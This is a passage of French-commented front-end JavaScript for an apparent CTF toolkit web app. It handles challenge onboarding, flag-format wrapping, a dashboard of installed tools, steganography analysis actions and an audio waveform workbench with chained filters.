  input.addEventListener("change", obRenderDropFiles);
  ["dragenter", "dragover"].forEach(ev => zone.addEventListener(ev, (e) => {
    e.preventDefault(); e.stopPropagation(); zone.classList.add("dragover");
  }));
  ["dragleave", "dragend"].forEach(ev => zone.addEventListener(ev, (e) => {
    if (ev === "dragleave" && zone.contains(e.relatedTarget)) return;
    zone.classList.remove("dragover");
  }));
  zone.addEventListener("drop", (e) => {
    e.preventDefault(); e.stopPropagation(); zone.classList.remove("dragover");
    if (!e.dataTransfer || !e.dataTransfer.files.length) return;
    try { input.files = e.dataTransfer.files; } catch { /* vieux navigateur */ }
    obRenderDropFiles();
  });
})();

// Entrée sans rien avoir coché/déposé = pas de fichier associé, mais
// l'étape avance quand même (ce n'est pas bloquant).
function obFileNext() {
  updateDefaultChallName();
  obGo("ob-screen-chall");
  $("#ob-new-chall").focus();
  $("#ob-new-chall").select();
}
$("#ob-btn-file-next").addEventListener("click", obFileNext);
$("#ob-new-file").addEventListener("keydown", (e) => {
  if (e.key === "Enter" && e.target.tagName !== "BUTTON") { e.preventDefault(); obFileNext(); }
});

$("#ob-btn-create").addEventListener("click", async () => {
  const ctf = $("#ob-new-ctf").value.trim();
  const cat = wizard.category;
  let chall = $("#ob-new-chall").value.trim();
  if (!ctf) { alert("Donne un nom de CTF."); return; }
  if (!cat) { alert("Choisis une catégorie."); return; }
  if (!chall) { chall = autoChallName(cat); }  // jamais bloquant : nom par défaut
  const manualFiles = $("#ob-new-files").files;
  const out = $("#ob-create-output");
  out.textContent = "Création + analyse en cours…";
  try {
    let r;
    if (manualFiles.length) {
      const fd = new FormData();
      for (const f of manualFiles) fd.append("files", f);
      r = await API.postForm(`/api/ctfs/${enc(ctf)}/${enc(cat)}/${enc(chall)}`, fd);
    }
    if (wizard.selectedDownloads.size) {
      r = await API.post(`/api/ctfs/${enc(ctf)}/${enc(cat)}/${enc(chall)}/import-from-downloads`,
        { filenames: Array.from(wizard.selectedDownloads) });
    }
    if (!r) {
      r = await API.postForm(`/api/ctfs/${enc(ctf)}/${enc(cat)}/${enc(chall)}`, new FormData());
    }
    out.textContent = formatResult(r);
    const fmt = $("#ob-new-ctf-flagfmt").value.trim();
    if (fmt) { try { await saveFlagFormat(ctf, fmt); } catch (e) { showToast("Format de flag refusé : " + escapeHtml(e.message), 5000, "fail"); } }
    wizard.selectedDownloads.clear();
    $("#ob-new-files").value = "";
    await setActiveChallenge(ctf, cat, chall);
    endOnboarding(cat);
    toastChallenge("Challenge créé :");
  } catch (err) { out.textContent = "Erreur: " + err.message; }
});

// ── Confirmation flottante -- toujours visible, quel que soit l'onglet sur
// lequel on atterrit ensuite, contrairement aux 3 menus de la barre du haut
// qui peuvent passer inaperçus juste après avoir choisi/repris un challenge.
function showToast(html, ms = 4000, kind = "") {
  const c = $("#toast-container");
  const el = document.createElement("div");
  el.className = "toast" + (kind ? ` toast-${kind}` : "");
  el.innerHTML = html;
  c.appendChild(el);
  setTimeout(() => {
    el.classList.add("toast-out");
    setTimeout(() => el.remove(), 250);
  }, ms);
}
function toastChallenge(prefix) {
  showToast(`${prefix} <b>${escapeHtml(state.chall)}</b><br><span class="muted">${escapeHtml(state.ctf)} / ${escapeHtml(state.cat)}</span>`);
}

// ── État visible de chaque bouton : en cours / réussi / échec ──────────
// Avant, un clic ne montrait rien tant que la réponse n'arrivait pas (et
// une erreur passait souvent inaperçue). Plutôt que retoucher la centaine
// de boutons un par un : on retient le dernier bouton cliqué, et tout
// appel d'API qui part juste après (ou pendant qu'il tourne encore) lui
// est rattaché. Le bouton passe en « en cours » (spinner), puis vert ✓ ou
// rouge ✕ quelques secondes ; une erreur s'affiche aussi en notification.
const btnState = { last: null, lastAt: 0, byCall: new Map(), pending: new Map() };
document.addEventListener("click", (e) => {
  const b = e.target.closest("button");
  if (b) { btnState.last = b; btnState.lastAt = performance.now(); }
}, true);
function setBtnPhase(btn, phase) {
  btn.classList.remove("is-busy", "is-ok", "is-fail");
  clearTimeout(btn._phaseTimer);
  if (phase) btn.classList.add(`is-${phase}`);
  btn.setAttribute("aria-busy", phase === "busy" ? "true" : "false");
  if (phase === "ok" || phase === "fail") {
    btn._phaseTimer = setTimeout(() => btn.classList.remove("is-ok", "is-fail"), phase === "ok" ? 1800 : 4000);
  }
}
API.listen((ev) => {
  if (ev.phase === "start") {
    const b = btnState.last;
    const recent = b && (performance.now() - btnState.lastAt < 600 || btnState.pending.get(b) > 0);
    if (!recent || !b.isConnected) return;
    btnState.byCall.set(ev.id, b);
    btnState.pending.set(b, (btnState.pending.get(b) || 0) + 1);
    if (b._failed === undefined || btnState.pending.get(b) === 1) b._failed = false;
    setBtnPhase(b, "busy");
    return;
  }
  const b = btnState.byCall.get(ev.id);
  if (!b) return;
  btnState.byCall.delete(ev.id);
  if (ev.phase === "error") b._failed = true;
  const left = (btnState.pending.get(b) || 1) - 1;
  btnState.pending.set(b, left);
  if (left <= 0) {
    btnState.pending.delete(b);
    // laisse une courte fenêtre : un handler qui enchaîne deux appels
    // (await A puis B) ne doit pas clignoter vert entre les deux
    btnState.lastAt = performance.now();
    setBtnPhase(b, b._failed ? "fail" : "ok");
  }
});
// Erreurs jamais rattrapées par un handler : visibles plutôt que muettes
// dans la console.
window.addEventListener("unhandledrejection", (e) => {
  const msg = (e.reason && e.reason.message) || String(e.reason || "erreur inconnue");
  showToast(`${ic("x")}${escapeHtml(msg)}`, 6000, "fail");
});
// Les anciennes alert() bloquaient la page ; une notification suffit.
window.alert = (msg) => {
  const s = String(msg ?? "");
  const kind = /impossible|erreur|échec|invalide|pas connecté|absent|d'abord/i.test(s) ? "fail" : "ok";
  showToast(escapeHtml(s).replace(/\n/g, "<br>"), kind === "fail" ? 6000 : 3500, kind);
};

// ── Reprendre un challenge existant (3 écrans plein écran : CTF -> catégorie -> challenge) ──
const obResume = { ctf: "", cat: "" };

$("#ob-btn-resume").addEventListener("click", async () => {
  const ctfs = await API.get("/api/ctfs");
  $("#ob-resume-ctf-tiles").innerHTML = ctfs.length
    ? ctfs.map(c => `<button type="button" class="tile big ob-pick-ctf" data-v="${c}"><span class="tile-title">${c}</span></button>`).join("")
    : `<p class="muted">Aucun challenge existant pour l'instant.</p>`;
  $$(".ob-pick-ctf").forEach(b => b.addEventListener("click", async () => {
    obResume.ctf = b.dataset.v;
    $("#ob-resume-cat-breadcrumb").textContent = obResume.ctf;
    const cats = await API.get(`/api/ctfs/${enc(obResume.ctf)}`);
    $("#ob-resume-cat-tiles").innerHTML = cats.length
      ? cats.map(c => `<button type="button" class="tile big ob-pick-rcat" data-v="${c}"><span class="tile-title">${c}</span></button>`).join("")
      : `<p class="muted">Aucune catégorie pour ce CTF.</p>`;
    $$(".ob-pick-rcat").forEach(cb => cb.addEventListener("click", async () => {
      obResume.cat = cb.dataset.v;
      $("#ob-resume-chall-breadcrumb").textContent = `${obResume.ctf} / ${obResume.cat}`;
      const challs = await API.get(`/api/ctfs/${enc(obResume.ctf)}/${enc(obResume.cat)}/_summary`);
      $("#ob-resume-chall-tiles").innerHTML = challs.length ? challs.map(ch => `
        <button type="button" class="tile big ob-pick-rchall" data-v="${ch.name}">
          <span class="tile-title">${ch.solved ? ic("check", "ic-flag") : ""}${ch.name}</span>
          <span class="tile-sub${ch.solved ? " ob-chall-tile-solved" : ""}">${ch.solved ? `flag trouvé : ${ch.flag}` : "pas encore résolu"} -- dernière activité ${fmtTime(ch.mtime)}</span>
        </button>`).join("") : `<p class="muted">Aucun challenge dans cette catégorie.</p>`;
      $$(".ob-pick-rchall").forEach(chb => chb.addEventListener("click", async () => {
        await setActiveChallenge(obResume.ctf, obResume.cat, chb.dataset.v);
        endOnboarding(obResume.cat);
        toastChallenge("Challenge repris :");
      }));
      obGo("ob-resume-chall");
    }));
    obGo("ob-resume-cat");
  }));
  obGo("ob-resume-ctf");
});

// ── Notes / flag ─────────────────────────────────────────────────────
$("#btn-save-notes").addEventListener("click", async () => {
  if (!requireChallenge()) return;
  await API.put(`/api/ctfs/${enc(state.ctf)}/${enc(state.cat)}/${enc(state.chall)}/notes`, { content: $("#notes-editor").value });
  alert("notes.md enregistré.");
});
$("#btn-set-flag").addEventListener("click", async () => {
  if (!requireChallenge()) return;
  await API.post(`/api/ctfs/${enc(state.ctf)}/${enc(state.cat)}/${enc(state.chall)}/flag`, { flag: $("#flag-input").value });
  await refreshChallenge();
  alert("Flag enregistré dans notes.md ");
});

// ── Format de flag du CTF + bouton « Emballer » ──────────────────────
// Chaque CTF a son format (« RM{} », « flag{} »…), rangé côté serveur dans
// CTF_DIR/<ctf>/.ctf.json. Partout où l'appli trouve un flag, un petit
// bouton « Emballer » ajoute préfixe + accolades si absents (wrapFlag, dans
// flagfmt.js), copie le résultat et l'enregistre comme flag du challenge
// actif. Sans challenge actif, le format est gardé dans le navigateur.
const flagFormats = {};   // cache : ctf -> "RM{}" ("" = pas de format)
const FREE_FMT_KEY = "ctftk-flagfmt-free";
async function getFlagFormat(ctf) {
  if (!ctf) { try { return localStorage.getItem(FREE_FMT_KEY) || ""; } catch (e) { return ""; } }
  if (!(ctf in flagFormats)) {
    try { flagFormats[ctf] = (await API.get(`/api/ctfs/${enc(ctf)}/flag-format`)).flag_format || ""; }
    catch (e) { return ""; }
  }
  return flagFormats[ctf];
}
async function saveFlagFormat(ctf, fmt) {
  fmt = normalizeFlagFormat(fmt);
  if (!ctf) {
    try { localStorage.setItem(FREE_FMT_KEY, fmt); } catch (e) { /* navigation privée */ }
  } else {
    const r = await API.post(`/api/ctfs/${enc(ctf)}/flag-format`, { flag_format: fmt });
    flagFormats[ctf] = r.flag_format || "";
    fmt = flagFormats[ctf];
  }
  renderFlagFormatInfo();
  return fmt;
}
async function askFlagFormat(ctf) {
  const cur = await getFlagFormat(ctf);
  const v = prompt(`Format des flags ${ctf ? `du CTF « ${ctf} »` : "(aucun challenge actif)"} ?\nEx. : RM{}   flag{}   CTF{}`, cur || "");
  if (v === null || !v.trim()) return null;
  try { return await saveFlagFormat(ctf, v); }
  catch (e) { showToast("Format refusé : " + escapeHtml(e.message), 5000, "fail"); return null; }
}
// Petit bouton à poser à côté de chaque flag affiché.
function flagWrapBtn(text) {
  if (!text) return "";
  return `<button type="button" class="flag-wrap-btn" data-flag="${escapeHtml(text)}"
    title="Emballer au format du CTF (préfixe + accolades), copier et enregistrer comme flag du challenge">${ic("flag")}Emballer</button>`;
}
async function useFlag(raw) {
  let fmt = await getFlagFormat(state.ctf);
  if (!fmt) { fmt = await askFlagFormat(state.ctf); if (!fmt) return; }
  const flag = wrapFlag(raw, fmt);
  if (!flag) return;
  await copyToClipboard(flag);
  let saved = false;
  if (state.ctf && state.cat && state.chall) {
    try {
      await API.post(`/api/ctfs/${enc(state.ctf)}/${enc(state.cat)}/${enc(state.chall)}/flag`, { flag });
      saved = true;
      await refreshChallenge();
    } catch (e) { /* copié quand même */ }
  }
  showToast(`${ic("flag")}<b><code>${escapeHtml(flag)}</code></b><br><span class="muted">copié${saved
    ? ` et enregistré comme flag de <b>${escapeHtml(state.chall)}</b>` : " -- aucun challenge actif, pas enregistré"}</span>`, 7000, "ok");
}
// Délégation en phase de capture : le bouton vit souvent dans une tuile
// cliquable, dont le clic ne doit pas partir en même temps.
document.addEventListener("click", (e) => {
  const b = e.target.closest && e.target.closest(".flag-wrap-btn");
  if (!b) return;
  e.preventDefault(); e.stopPropagation();
  useFlag(b.dataset.flag);
}, true);

// Encadré flag du dashboard : format visible et modifiable + « Emballer ».
async function renderFlagFormatInfo() {
  const info = $("#flagfmt-info");
  if (!info) return;
  const fmt = await getFlagFormat(state.ctf);
  const p = flagPrefix(fmt);
  $("#flag-input").placeholder = fmt ? `${p}{...}` : "CTF{...}";
  info.innerHTML = fmt
    ? `Format du CTF : <code>${escapeHtml(fmt)}</code> · <a href="#" id="flagfmt-edit">modifier</a>`
    : `Pas encore de format de flag pour ce CTF · <a href="#" id="flagfmt-edit">le définir</a>`;
  $("#flagfmt-edit").addEventListener("click", (e) => { e.preventDefault(); askFlagFormat(state.ctf); });
}
$("#btn-wrap-flag").addEventListener("click", async () => {
  const inp = $("#flag-input");
  if (!inp.value.trim()) { inp.focus(); return; }
  let fmt = await getFlagFormat(state.ctf);
  if (!fmt) { fmt = await askFlagFormat(state.ctf); if (!fmt) return; }
  inp.value = wrapFlag(inp.value, fmt);
});

// ── Dashboard : outils installés ────────────────────────────────────
// Regroupés par usage, avec pour chaque outil manquant la commande exacte
// pour la distribution détectée. Revérifié tout seul toutes les 10 s quand
// le Dashboard est affiché (et au retour sur la fenêtre) : un outil installé
// pendant que l'appli tourne apparaît sans recharger la page.
let toolsLast = null;
async function loadToolsStatus() {
  const s = await API.get("/api/tools/status");
  toolsLast = s;
  const el = $("#tools-status");
  const groups = {};
  for (const t of s.tools) (groups[t.group] ||= []).push(t);
  el.innerHTML = Object.entries(groups).map(([g, ts]) => {
    const ok = ts.filter(t => t.ok).length;
    return `<div class="tools-group">
      <div class="tools-group-title">${escapeHtml(g)} <span class="muted">${ok}/${ts.length}</span></div>
      <div class="tools-grid">${ts.map(t =>
        `<div class="tool-chip ${t.ok ? "ok" : "missing"}" title="${t.ok ? "installé" : "manquant -- " + escapeHtml(t.install)}">${escapeHtml(t.name)}</div>`
      ).join("")}</div></div>`;
  }).join("");
  const total = s.tools.length, missing = s.missing_count;
  const distroName = { arch: "Arch / CachyOS", debian: "Debian / Ubuntu", other: "distribution non reconnue" }[s.distro] || s.distro;
  $("#tools-summary").textContent = `${total - missing}/${total} installés · ${distroName}`;
  $("#btn-tools-install").style.display = missing ? "" : "none";
  $("#tools-refreshed").textContent = "vérifié à " + new Date().toLocaleTimeString([], { hour: "2-digit", minute: "2-digit", second: "2-digit" });
  const cmdBox = $("#tools-install-cmd");
  if (missing) {
    const lines = [];
    if (s.bulk_install) lines.push("# paquets des dépôts, en une commande :", s.bulk_install, "");
    const extras = s.tools.filter(t => !t.ok && t.install && !s.bulk_install.includes(t.install.split(" ").pop()));
    if (extras.length) { lines.push("# le reste :"); for (const t of extras) lines.push(`${t.name.padEnd(13)} ${t.install}`); }
    lines.push("", `# ou tout d'un coup : bash ${s.setup_script}`);
    cmdBox.textContent = lines.join("\n");
  }
  cmdBox.style.display = missing ? "" : "none";
}
$("#btn-tools-refresh").addEventListener("click", loadToolsStatus);
$("#btn-tools-install").addEventListener("click", async () => {
  const r = await API.post("/api/tools/install");
  if (r.ok) {
    showToast(`Installation lancée dans <b>${escapeHtml(r.terminal)}</b> : tape ton mot de passe sudo dans ce terminal. La liste se met à jour toute seule.`, 7000, "ok");
  } else {
    showToast(`${escapeHtml(r.reason)}<br><code>${escapeHtml(r.command)}</code>`, 9000, "fail");
    $("#tools-install-cmd").scrollIntoView({ behavior: "smooth", block: "center" });
  }
});
setInterval(() => {
  if (document.hidden || !$("#view-dashboard").classList.contains("active")) return;
  if (document.body.classList.contains("onboarding-active")) return;
  loadToolsStatus().catch(() => {});
}, 10000);
window.addEventListener("focus", () => { if (toolsLast) loadToolsStatus().catch(() => {}); });

// ── STEGO ────────────────────────────────────────────────────────────
function selectedStegoFile() { return $("#stego-file").value; }

const STEGO_IMAGE_EXT = /\.(png|jpe?g|gif|bmp|webp|tiff?)$/i;
const STEGO_AUDIO_EXT = /\.(wav|mp3|flac|ogg|m4a)$/i;

// Un challenge renomme souvent le fichier (ex: image.png -> image.txt) pour
// cacher son vrai type -- l'extension seule ment alors. On lit les premiers
// octets pour corriger le classement même sans cliquer "Identifier" avant.
async function sniffMagicType(url) {
  try {
    const r = await fetch(url, { headers: { Range: "bytes=0-15" } });
    const buf = new Uint8Array(await r.arrayBuffer());
    const hex = [...buf.slice(0, 12)].map(b => b.toString(16).padStart(2, "0")).join("");
    if (hex.startsWith("89504e47")) return "image";               // PNG
    if (hex.startsWith("ffd8ff")) return "image";                  // JPEG
    if (hex.startsWith("474946383761") || hex.startsWith("474946383961")) return "image"; // GIF87a/89a
    if (hex.startsWith("424d")) return "image";                    // BMP
    if (hex.startsWith("52494646") && hex.slice(16, 24) === "57415645") return "audio";   // RIFF....WAVE
    if (hex.startsWith("49443303") || hex.startsWith("fffb") || hex.startsWith("fff3")) return "audio"; // MP3
    if (hex.startsWith("664c6143")) return "audio";                // FLAC
    if (hex.startsWith("4f676753")) return "audio";                // OGG
  } catch { /* pas grave -- on garde le classement par extension */ }
  return null;
}

// N'affiche que le groupe d'actions qui s'applique au type du fichier
// choisi -- une image n'a pas de "split stéréo audio" à proposer, et
// inversement une interface audio ne montre aucun outil image (diff pixel,
// palette couleurs...). Des cartes entières peuvent porter [data-group]
// (pas seulement des tuiles), ex: "Comparer deux fichiers" / "Palette
// couleurs" qui n'ont de sens que pour une image.
// Repère le dernier fichier réellement sélectionné -- refreshChallenge()
// (appelé après chaque action, y compris les filtres audio) reconstruit
// #stego-file à l'identique et redéclenche ce handler : sans ce garde-fou,
// l'atelier audio se réinitialiserait (résultat affiché effacé, chaînage
// perdu) alors que le fichier choisi par l'utilisateur n'a pas changé.
let lastStegoFilePath;
let stegoSniffedType; // résultat du sniff par octets magiques pour le fichier courant

function applyStegoType(path, type, loadAudio) {
  const note = $("#stego-filetype-note");
  let hiddenGroups = 0;
  $$("[data-group]").forEach(el => {
    const group = el.dataset.group;
    const show = group === "general" || group === type;
    el.style.display = show ? "" : "none";
    if (!show) hiddenGroups++;
  });

  const badge = $("#stego-file-type");
  badge.textContent = path ? { image: "image", audio: "audio", other: "texte / binaire" }[type] : "";
  badge.className = "stego-type-badge " + (path ? type : "");

  if (!path) {
    note.textContent = "Aucun fichier dans files/ pour ce challenge.";
    if (loadAudio) { loadAudioWorkbenchFile(null); runStegoAuto(null, type); }
    return;
  }
  if (type === "other") note.textContent = "Pas une image ni un son : seuls les outils généraux s'appliquent (identification, binwalk, steghide/stegseek…).";
  else note.textContent = type === "image"
    ? "Toutes les vues sont générées : clique une vignette (ou ← →), survole l'image pour lire les pixels."
    : "Atelier audio : les filtres s'appliquent juste en dessous de l'original.";
  if (loadAudio) {
    loadAudioWorkbenchFile(type === "audio" ? path : null);
    if (type !== "image") { lab.views = []; lab.key = ""; }
    runStegoAuto(path, type);
  }
}

function updateStegoTiles() {
  const path = selectedStegoFile();
  let type = "other";
  if (STEGO_IMAGE_EXT.test(path)) type = "image";
  else if (STEGO_AUDIO_EXT.test(path)) type = "audio";

  // clé = challenge + fichier : deux challenges peuvent avoir un image.png
  const changed = stegoKey(path) !== lastStegoFilePath;
  lastStegoFilePath = stegoKey(path);
  if (changed) stegoSniffedType = undefined;
  applyStegoType(path, type, changed);

  // L'extension peut mentir (challenge qui renomme image.png en .txt) --
  // on corrige dès que possible via les octets magiques, sans attendre un
  // clic sur "Identifier".
  if (type === "other" && path) {
    sniffMagicType(fileUrl("files", path)).then(sniffed => {
      if (sniffed && path === selectedStegoFile()) {
        stegoSniffedType = sniffed;
        applyStegoType(path, sniffed, true);
      }
    });
  }
}
$("#stego-file").addEventListener("change", updateStegoTiles);

$$("[data-stego]").forEach(btn => btn.addEventListener("click", async () => {
  if (!requireChallenge()) return;
  const relpath = selectedStegoFile();
  if (!relpath) { alert("Choisis un fichier."); return; }
  const action = btn.dataset.stego;
  const out = $("#stego-output");
  const gallery = $("#stego-gallery");
  const title = btn.querySelector(".tile-title")?.textContent || btn.textContent.trim();
  gallery.innerHTML = "";
  out.textContent = "en cours…";
  revealStegoResult(title);
  const base = `/api/stego/${enc(state.ctf)}/${enc(state.cat)}/${enc(state.chall)}`;
  try {
    let r;
    switch (action) {
      case "identify":
        r = await API.post(`${base}/identify`, null, { relpath });
        renderBinwalkSignatures(r.binwalk_signatures);
        // réparation de hauteur PNG déjà faite automatiquement -- montre
        // tout de suite le PNG réparé et la zone révélée, cliquables en
        // grand, sans attendre que l'utilisateur aille fouiller le JSON.
        showGallery(gallery, [
          r.png_dimension_fix?.fixed_png,
          r.png_dimension_fix?.revealed_crop,
          r.png_dimension_fix?.ocr_mask,
        ].filter(Boolean), "img");
        break;
      case "binwalk-extract":
        r = await API.post(`${base}/binwalk-extract`, null, { relpath });
        showGallery(gallery, (r.extracted || []).map(p => `loot/${p}`).filter(p => /\.(png|jpe?g|gif|bmp|webp)$/i.test(p)), "img");
        break;
      case "zsteg": r = await API.post(`${base}/zsteg`, null, { relpath }); break;
      case "steghide-extract": r = await API.post(`${base}/steghide-extract`, { passphrase: $("#steghide-pass").value }, { relpath }); break;
      case "stegseek": r = await API.post(`${base}/stegseek`, null, { relpath }); break;
      case "lsb-quick": r = await API.post(`${base}/lsb-quick`, null, { relpath }); break;
      case "bitplanes":
        r = await API.post(`${base}/bitplanes`, null, { relpath });
        showGallery(gallery, r.files, "img");
        break;
      case "channels":
        r = await API.post(`${base}/channels`, null, { relpath });
        showGallery(gallery, r.files, "img");
        break;
      case "audio-channels":
        r = await API.post(`${base}/audio-channels`, null, { relpath });
        showGallery(gallery, r.files, "audio");
        break;
      case "spectrogram":
        r = await API.post(`${base}/spectrogram`, null, { relpath });
        showGallery(gallery, [r.file], "img");
        break;
      case "fix-png-dimensions":
        r = await API.post(`${base}/fix-png-dimensions`, null, { relpath });
        showGallery(gallery, [r.fixed_png, r.revealed_crop].filter(Boolean), "img");
        break;
      case "png-chunks": r = await API.post(`${base}/png-chunks`, null, { relpath }); break;
      case "extract-appended": r = await API.post(`${base}/extract-appended`, null, { relpath }); break;
      case "gif-frames": r = await API.post(`${base}/gif-frames`, null, { relpath }); break;
      case "wav-lsb-extract": r = await API.post(`${base}/wav-lsb-extract`, null, { relpath }); break;
      case "pdf-scan": r = await API.post(`${base}/pdf-scan`, null, { relpath }); break;
      case "whitespace-decode": r = await API.post(`${base}/whitespace-decode`, null, { relpath }); break;
      case "jpeg-sof-info": r = await API.post(`${base}/jpeg-sof-info`, null, { relpath }); break;
    }
    out.textContent = formatResult(r);
    revealStegoResult(title, !(r && r.ok === false));
    await refreshChallenge(); // de nouveaux fichiers peuvent être apparus dans scans/loot
  } catch (e) { out.textContent = "Erreur : " + e.message; revealStegoResult(title, false); }
}));

// ── Atelier audio : forme d'onde façon Audacity (canvas, pas un simple
// <audio controls>), presets de filtres en un clic -- une image/un chiffre
// dont on ne devine pas l'unité est remplacé par des boutons dont le libellé
// EST la valeur (ex: "Ralentir ×0.5") -- un réglage fin repliable pour les
// cas précis, et un second lecteur pour voir/entendre le résultat avant de
// l'enchaîner comme nouvelle base (ex: inverser PUIS ralentir).
function makeWavePlayer({ canvasId, audioId, playBtnId, curId, durId }) {
  const canvas = $(`#${canvasId}`), audioEl = $(`#${audioId}`), playBtn = $(`#${playBtnId}`);
  const curEl = $(`#${curId}`), durEl = $(`#${durId}`);
  const g = canvas.getContext("2d");
  let peaks = null, raf = null;

  function fmtT(s) {
    if (!isFinite(s) || s < 0) return "0:00";
    return `${Math.floor(s / 60)}:${String(Math.floor(s % 60)).padStart(2, "0")}`;
  }
  function draw() {
    const w = canvas.clientWidth || 600, h = canvas.clientHeight || 120, dpr = window.devicePixelRatio || 1;
    if (canvas.width !== Math.round(w * dpr) || canvas.height !== Math.round(h * dpr)) {
      canvas.width = Math.round(w * dpr); canvas.height = Math.round(h * dpr);
    }
    g.setTransform(dpr, 0, 0, dpr, 0, 0);
    g.fillStyle = "#050507"; g.fillRect(0, 0, w, h);
    const mid = h / 2;
    if (peaks) {
      g.fillStyle = "#e8ff52";
      const n = peaks.length, colW = Math.max(1, w / n);
      for (let i = 0; i < n; i++) {
        const [mn, mx] = peaks[i];
        const y1 = mid - mx * (mid - 4), y2 = mid - mn * (mid - 4);
        g.fillRect((i / n) * w, y1, colW, Math.max(1, y2 - y1));
      }
    } else {
      g.fillStyle = "#4a4a58"; g.font = "13px sans-serif";
      g.fillText("(aucun fichier audio sélectionné)", 10, mid + 4);
    }
    if (audioEl.duration) {
      const px = (audioEl.currentTime / audioEl.duration) * w;
      g.strokeStyle = "#ff2f6e"; g.lineWidth = 2;
      g.beginPath(); g.moveTo(px, 0); g.lineTo(px, h); g.stroke();
    }
  }
  function loopDraw() { draw(); if (!audioEl.paused) raf = requestAnimationFrame(loopDraw); }

  async function load(url) {
    peaks = null; audioEl.pause(); playBtn.innerHTML = ic("play");
    curEl.textContent = "0:00"; durEl.textContent = "0:00";
    audioEl.src = url || "";
    draw();
    if (!url) return;
    try {
      const buf = await (await fetch(url)).arrayBuffer();
      const actx = new (window.AudioContext || window.webkitAudioContext)();
      const audioBuf = await actx.decodeAudioData(buf);
      const data = audioBuf.getChannelData(0);
      const cols = 900, block = Math.max(1, Math.floor(data.length / cols));
      const p = [];
      for (let i = 0; i < cols; i++) {
        let mn = 0, mx = 0;
        const start = i * block, end = Math.min(start + block, data.length);
        for (let j = start; j < end; j++) { const v = data[j]; if (v < mn) mn = v; if (v > mx) mx = v; }
        p.push([mn, mx]);
      }
      peaks = p;
      actx.close();
    } catch (e) { /* décodage impossible (format exotique) -- la lecture marche quand même */ }
    draw();
  }

  playBtn.addEventListener("click", () => { if (audioEl.paused) audioEl.play().catch(() => {}); else audioEl.pause(); });
  audioEl.addEventListener("play", () => { playBtn.innerHTML = ic("pause"); loopDraw(); });
  audioEl.addEventListener("pause", () => { playBtn.innerHTML = ic("play"); if (raf) cancelAnimationFrame(raf); draw(); });
  audioEl.addEventListener("ended", () => { playBtn.innerHTML = ic("play"); draw(); });
  audioEl.addEventListener("timeupdate", () => { curEl.textContent = fmtT(audioEl.currentTime); });
  audioEl.addEventListener("loadedmetadata", () => { durEl.textContent = fmtT(audioEl.duration); draw(); });
  canvas.addEventListener("click", (e) => {
    if (!audioEl.duration) return;
    const rect = canvas.getBoundingClientRect();
    audioEl.currentTime = ((e.clientX - rect.left) / rect.width) * audioEl.duration;
  });
  window.addEventListener("resize", () => draw());
  draw();
  return { load };
}

const audioOrigPlayer = makeWavePlayer({ canvasId: "audio-wave-canvas", audioId: "audio-wave-audio", playBtnId: "audio-play-toggle", curId: "audio-wave-cur", durId: "audio-wave-dur" });
const audioResultPlayer = makeWavePlayer({ canvasId: "audio-result-canvas", audioId: "audio-result-audio", playBtnId: "audio-result-play-toggle", curId: "audio-result-cur", durId: "audio-result-dur" });

let audioWorkbenchRelpath = null;
let audioChain = []; // [{mode, value}] -- toujours recalculée depuis le fichier d'origine

function loadAudioWorkbenchFile(relpath) {
  audioWorkbenchRelpath = relpath;
  audioChain = [];
  renderAudioChain();
  $("#audio-result-label").textContent = "Résultat : clique un filtre ci-dessous, il s'affiche ici";
  audioResultPlayer.load(null);
  $("#audio-reshape-output").textContent = "";
  $("#audio-bpm-detected").textContent = "BPM non détecté pour l'instant.";
  $("#audio-bpm-target").value = "";
  audioOrigPlayer.load(relpath ? fileUrl("files", relpath) : null);
}

const AUDIO_MODE_LABEL = { tempo: v => `Vitesse ×${v}`, pitch: v => `Hauteur ${v > 0 ? "+" : ""}${v}dt`, speed: v => `Bande ×${v}`, reverse: () => "Inverser", bpm: v => `BPM → ${v}` };
function audioStepLabel(step) { return (AUDIO_MODE_LABEL[step.mode] || (v => step.mode))(step.value); }

function renderAudioChain() {
  const el = $("#audio-chain-list");
  if (!audioChain.length) {
    el.innerHTML = `<span class="muted">Aucun effet pour l'instant -- clique un filtre ci-dessus pour l'ajouter ici.</span>`;
    return;
  }
  el.innerHTML = audioChain.map((step, i) =>
    `<span class="chain-chip">${i + 1}. ${escapeHtml(audioStepLabel(step))}<button type="button" class="chain-remove" data-idx="${i}" title="Retirer de la chaîne" aria-label="Retirer de la chaîne">${ic("x")}</button></span>`
  ).join("");
  el.querySelectorAll(".chain-remove").forEach(b => b.addEventListener("click", () => {
    audioChain.splice(parseInt(b.dataset.idx, 10), 1);
    runAudioChain();
  }));
}

// Recalcule TOUJOURS depuis le fichier d'origine en rejouant chaque maillon
// dans l'ordre (un appel /audio-reshape par maillon, chacun partant du
// résultat du précédent) -- ajouter ou retirer un effet ne laisse jamais de
// résultat intermédiaire ambigu, et "combiner" devient juste "cliquer
// plusieurs filtres à la suite".
async function runAudioChain() {
  renderAudioChain();
  const out = $("#audio-reshape-output");
  if (!audioWorkbenchRelpath) { alert("Choisis d'abord un fichier audio."); return; }
  if (!audioChain.length) {
    $("#audio-result-label").textContent = "Résultat : clique un filtre ci-dessous, il s'affiche ici";
    audioResultPlayer.load(null);
    out.textContent = "";
    return;
  }
  if (!requireChallenge()) return;
  const base = `/api/stego/${enc(state.ctf)}/${enc(state.cat)}/${enc(state.chall)}`;
  out.textContent = "";
  const panel = $("#audio-result-panel");
  panel.classList.add("is-loading");
  $("#audio-result-label").innerHTML = ic("loader-circle", "ic-spin") + escapeHtml(`calcul : ${audioChain.map(audioStepLabel).join(" puis ")}…`);
  panel.scrollIntoView({ behavior: "smooth", block: "nearest" });
  let relpath = audioWorkbenchRelpath, subdir = "files", r;
  try {
    for (const step of audioChain) {
      r = await API.post(`${base}/audio-reshape`, null, { relpath, mode: step.mode, value: step.value, subdir });
      relpath = r.file.split("/").slice(1).join("/");
      subdir = "scans";
    }
    $("#audio-result-label").innerHTML = ic("check", "ic-flag") + escapeHtml(`Résultat : ${audioChain.map(audioStepLabel).join(" puis ")}`);
    await audioResultPlayer.load(fileUrl("scans", relpath));
    panel.classList.remove("is-loading", "flash"); void panel.offsetWidth; panel.classList.add("flash");
    await refreshChallenge();
  } catch (e) {
    $("#audio-result-label").innerHTML = ic("x", "ic-fail") + escapeHtml("Échec : " + e.message);
    showToast(escapeHtml(e.message), 6000, "fail");
  } finally { panel.classList.remove("is-loading"); }
}

$$(".audio-preset").forEach(btn => btn.addEventListener("click", () => {
  audioChain.push({ mode: btn.dataset.mode, value: parseFloat(btn.dataset.value) || 0 });
  runAudioChain();
}));
$("#btn-audio-chain-clear").addEventListener("click", () => { audioChain = []; runAudioChain(); });

